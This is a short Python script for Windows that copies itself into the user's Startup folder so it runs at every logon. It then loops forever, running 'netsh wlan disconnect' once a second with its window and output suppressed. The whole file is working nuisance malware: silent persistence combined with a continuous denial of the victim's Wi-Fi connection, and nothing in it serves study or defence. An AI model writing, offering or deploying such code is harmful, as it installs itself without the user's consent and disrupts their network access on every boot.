import time
import os
import shutil
import sys
import subprocess

if getattr(sys, "frozen", False):
    path = sys.executable
else:
    path = os.path.abspath(__file__)

appdata = os.environ.get("APPDATA")

if not appdata:
    raise EnvironmentError("APPDATA not found")

startup = os.path.join(
    appdata,
    "Microsoft",
    "Windows",
    "Start Menu",
    "Programs",
    "Startup"
)

os.makedirs(startup, exist_ok=True)

destination = os.path.join(
    startup,
    os.path.basename(path)
)
if not os.path.isfile(destination):
    if os.path.abspath(path) != os.path.abspath(destination):
        shutil.copy2(path, destination)

while True:
    subprocess.run(
        "netsh wlan disconnect",
        shell=True,
        creationflags=subprocess.CREATE_NO_WINDOW,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL
    )
    time.sleep(1)